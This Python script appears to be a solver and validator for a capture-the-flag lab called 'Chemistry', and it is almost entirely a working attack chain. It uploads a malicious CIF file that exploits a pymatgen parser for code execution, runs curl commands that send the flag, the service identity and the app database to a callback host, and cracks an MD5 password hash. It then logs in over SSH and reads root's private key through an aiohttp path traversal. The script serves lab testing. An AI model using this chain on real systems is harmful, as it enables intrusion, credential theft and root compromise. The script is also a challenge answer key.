from __future__ import annotations

import hashlib
import http.server
import os
import pathlib
import re
import socket
import socketserver
import subprocess
import tempfile
import threading
import time
import uuid

import requests

TARGET = os.environ.get("TARGET_URL", "http://chemistry-target:5000")
TARGET_HOST = os.environ.get("TARGET_HOST", "chemistry-target")
EXPECTED_WEB = os.environ["EXPECTED_WEB_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ.get("EXPECTED_ROOT_FLAG", "")
CHALLENGE_STAGE = os.environ.get("CHALLENGE_STAGE", "root").lower()
if CHALLENGE_STAGE not in {"web", "user", "root"}:
    raise SystemExit("CHALLENGE_STAGE must be web, user or root")
CALLBACK_PORT = 8001
DB_CAPTURE = pathlib.Path("/tmp/chemistry-live.db")
WEB_CAPTURE = pathlib.Path("/tmp/chemistry-web-flag.txt")
IDENTITY_CAPTURE = pathlib.Path("/tmp/chemistry-app-identity.txt")


class Callback(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        payload = self.rfile.read(length)
        if self.path == "/webflag":
            WEB_CAPTURE.write_bytes(payload)
        elif self.path == "/db":
            DB_CAPTURE.write_bytes(payload)
        elif self.path == "/identity":
            IDENTITY_CAPTURE.write_bytes(payload)
        else:
            self.send_error(404)
            return
        self.send_response(204)
        self.end_headers()

    def log_message(self, *_):
        pass


def run(command, timeout=20, check=True):
    return subprocess.run(command, check=check, capture_output=True, text=True, timeout=timeout)


def ssh_base():
    return [
        "ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR", "-o", "ConnectTimeout=5"
    ]


def main():
    server = socketserver.TCPServer(("0.0.0.0", CALLBACK_PORT), Callback)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()

    # Exercise ordinary application workflows before the exploit.
    session = requests.Session()
    landing = session.get(TARGET, timeout=10)
    assert landing.status_code == 200 and "Chemistry CIF Analyzer" in landing.text
    username = "ci-" + uuid.uuid4().hex[:10]
    registered = session.post(TARGET + "/register", data={"username": username, "password": "CiTestPass123!"}, allow_redirects=True, timeout=10)
    assert registered.status_code == 200
    login = session.post(TARGET + "/login", data={"username": username, "password": "CiTestPass123!"}, allow_redirects=True, timeout=10)
    assert login.status_code == 200 and "Your Structures" in login.text

    sample = session.get(TARGET + "/example.cif", timeout=10)
    assert sample.status_code == 200 and "attachment" in sample.headers.get("Content-Disposition", "").lower()
    uploaded = session.post(TARGET + "/upload", files={"file": ("example.cif", sample.content, "chemical/x-cif")}, allow_redirects=True, timeout=15)
    assert uploaded.status_code == 200 and "example.cif" in uploaded.text
    match = re.search(r'href="/structure/([0-9a-f-]{36})"', uploaded.text)
    assert match, "Normal CIF upload did not create a viewable structure"
    viewed = session.get(TARGET + "/structure/" + match.group(1), timeout=20)
    assert viewed.status_code == 200 and "Reduced formula" in viewed.text and "Atomic sites" in viewed.text

    # The malicious CIF reaches pymatgen's actual vulnerable transformation parser
    # only when the saved structure is viewed, matching the upstream behavior.
    callback_ip = socket.gethostbyname(socket.gethostname())
    callback_parts = [
        "curl -fsS --max-time 10 -X POST --data-binary @/home/app/web.txt "
        f"http://{callback_ip}:8001/webflag",
        "curl -fsS --max-time 10 -X POST --data-binary \"$(id -un)\" "
        f"http://{callback_ip}:8001/identity",
    ]
    if CHALLENGE_STAGE != "web":
        callback_parts.append(
            "curl -fsS --max-time 10 -X POST --data-binary @$(ls /home/app/instance/*.db) "
            f"http://{callback_ip}:8001/db"
        )
    callback_command = " && ".join(callback_parts)
    cif = """data_5yOhtAoR
_audit_creation_date 2018-06-08
_audit_creation_method "Pymatgen CIF Parser Arbitrary Code Execution Exploit"
loop_
_parent_propagation_vector.id
_parent_propagation_vector.kxkykz
k1 [0 0 0]

_space_group_magn.transform_BNS_Pp_abc  'a,b,[d for d in ().__class__.__mro__[1].__getattribute__ ( *[().__class__.__mro__[1]]+["__sub" + "classes__"]) () if d.__name__ == "BuiltinImporter"][0].load_module ("os").system ("{}");0,0,0'


_space_group_magn.number_BNS  62.448
_space_group_magn.name_BNS  "P  n'  m  a'  "
""".format(callback_command)
    with tempfile.NamedTemporaryFile("w", suffix=".cif", delete=False) as handle:
        handle.write(cif)
        malicious_path = pathlib.Path(handle.name)
    with malicious_path.open("rb") as handle:
        response = session.post(TARGET + "/upload", files={"file": ("audit.cif", handle, "chemical/x-cif")}, allow_redirects=True, timeout=15)
    assert response.status_code == 200 and "audit.cif" in response.text
    match = re.search(r'href="/structure/([0-9a-f-]{36})"', response.text)
    assert match, "Malicious CIF was not stored in the normal structure workflow"
    session.get(TARGET + "/structure/" + match.group(1), timeout=20)
    for _ in range(40):
        has_db = DB_CAPTURE.exists() and DB_CAPTURE.stat().st_size > 0
        if WEB_CAPTURE.exists() and IDENTITY_CAPTURE.exists() and (CHALLENGE_STAGE == "web" or has_db):
            break
        time.sleep(0.5)
    assert WEB_CAPTURE.exists() and WEB_CAPTURE.read_text().strip() == EXPECTED_WEB, "CIF parser RCE did not retrieve the exact app-level Web Flag"
    assert IDENTITY_CAPTURE.exists() and IDENTITY_CAPTURE.read_text().strip() == "app", "CIF parser RCE did not execute as the app service account"
    print("PASS: real CIF parser RCE retrieved the exact app-level Web Flag and confirmed app identity", flush=True)
    if CHALLENGE_STAGE == "web":
        server.shutdown()
        print("PASS: Web Challenge stops after its own Flag on a fresh target", flush=True)
        return

    assert DB_CAPTURE.exists() and DB_CAPTURE.stat().st_size > 0, "No database callback from the real pymatgen parser RCE"

    # Recover the live SQLite hash and perform an offline dictionary check.
    import sqlite3
    connection = sqlite3.connect(str(DB_CAPTURE))
    row = connection.execute("SELECT username, password FROM user WHERE username='rosa'").fetchone()
    connection.close()
    assert row and row[1] == hashlib.md5(b"unicorniosrosados").hexdigest(), "Unexpected rosa hash in live application DB"
    recovered = next((candidate for candidate in ["password", "admin", "unicorniosrosados"] if hashlib.md5(candidate.encode()).hexdigest() == row[1]), None)
    assert recovered == "unicorniosrosados", "Offline credential recovery failed"

    user = run(["sshpass", "-p", recovered] + ssh_base() + ["-o", "PreferredAuthentications=password", "-o", "PubkeyAuthentication=no", f"rosa@{TARGET_HOST}", "cat /home/rosa/user.txt"], timeout=20)
    assert user.stdout.strip() == EXPECTED_USER, "SSH rosa did not return the exact User Flag"
    print("PASS: independent CIF-to-SSH player chain retrieved the exact User Flag", flush=True)
    if CHALLENGE_STAGE == "user":
        server.shutdown()
        print("PASS: User Challenge stops after its own Flag on a fresh target", flush=True)
        return

    # Reach the root-owned loopback-only aiohttp site through a real SSH local forward.
    tunnel = subprocess.Popen(
        ["sshpass", "-p", recovered] + ssh_base() + [
            "-N", "-L", "127.0.0.1:18888:127.0.0.1:8080", f"rosa@{TARGET_HOST}"
        ],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    try:
        monitor = None
        for _ in range(30):
            try:
                monitor = requests.get("http://127.0.0.1:18888/", timeout=2)
                if monitor.status_code == 200 and "System Status" in monitor.text:
                    break
            except requests.RequestException:
                pass
            time.sleep(0.5)
        assert monitor is not None and monitor.status_code == 200, "SSH local forward did not reach loopback monitor"

        private_key = None
        for depth in (3, 4, 5):
            traversal = "/assets/" + "../" * depth + "root/.ssh/id_rsa"
            result = subprocess.run(
                ["curl", "--path-as-is", "-fsS", "--max-time", "8", "http://127.0.0.1:18888" + traversal],
                capture_output=True,
                text=True,
                timeout=10,
            )
            if result.returncode == 0 and "PRIVATE KEY" in result.stdout:
                private_key = result.stdout
                break
        assert private_key, "aiohttp static traversal did not disclose the root SSH private key"
        key_path = pathlib.Path("/tmp/chemistry-root-key")
        key_path.write_text(private_key)
        key_path.chmod(0o600)
        root = run(ssh_base() + ["-i", str(key_path), "-o", "IdentitiesOnly=yes", f"root@{TARGET_HOST}", "cat /root/root.txt"], timeout=20)
        assert root.stdout.strip() == EXPECTED_ROOT, "Root SSH did not return the exact Root Flag"
    finally:
        tunnel.terminate()
        try:
            tunnel.wait(timeout=5)
        except subprocess.TimeoutExpired:
            tunnel.kill()
        server.shutdown()

    print("PASS: ordinary registration/login, benign CIF upload and analysis")
    print("PASS: malicious CIF -> real pymatgen RCE -> Web Flag -> live SQLite credential recovery")
    print("PASS: SSH rosa User Flag -> SSH local forward -> aiohttp path traversal -> root SSH Root Flag")
    print("PASS: Web, User and Root Flags exactly match the immutable release answers")


if __name__ == "__main__":
    main()
